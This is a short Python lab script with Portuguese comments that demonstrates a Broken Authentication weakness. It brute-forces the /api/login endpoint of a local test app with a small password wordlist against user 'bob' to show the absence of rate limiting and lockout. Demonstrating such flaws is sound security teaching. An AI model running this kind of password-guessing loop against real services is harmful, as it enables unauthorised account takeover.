"""
Ataque 2: Broken Authentication - força bruta de senha
---------------------------------------------------------
Demonstra que, por não haver rate limiting nem bloqueio de conta, é possível
tentar um dicionário inteiro de senhas contra /api/login sem nenhuma
penalidade de tempo ou bloqueio, até acertar a senha fraca do usuário 'bob'.

Uso:
    python attacks/02_broken_auth_bruteforce.py
"""
import time

import requests

BASE_URL = "http://localhost:5000"

# Dicionário pequeno só para demonstração em laboratório.
WORDLIST = ["123456", "password", "qwerty", "admin123", "bob123", "letmein"]


def main():
    username = "bob"
    print(f"[*] Tentando {len(WORDLIST)} senhas contra o usuário {username!r}, "
          f"sem nenhum atraso entre tentativas...")

    start = time.time()
    for attempt, password in enumerate(WORDLIST, start=1):
        r = requests.post(f"{BASE_URL}/api/login",
                           json={"username": username, "password": password})
        status = "SUCESSO" if r.ok else "falhou"
        print(f"    tentativa {attempt:02d}: senha={password!r:15} -> {status} "
              f"(HTTP {r.status_code})")
        if r.ok:
            elapsed = time.time() - start
            print(f"\n[!] Senha encontrada: {password!r} em {elapsed:.2f}s, "
                  f"{attempt} tentativas, nenhuma bloqueada.")
            return

    print("\n[*] Senha não estava na wordlist de exemplo (ajuste WORDLIST para testar outras).")


if __name__ == "__main__":
    main()
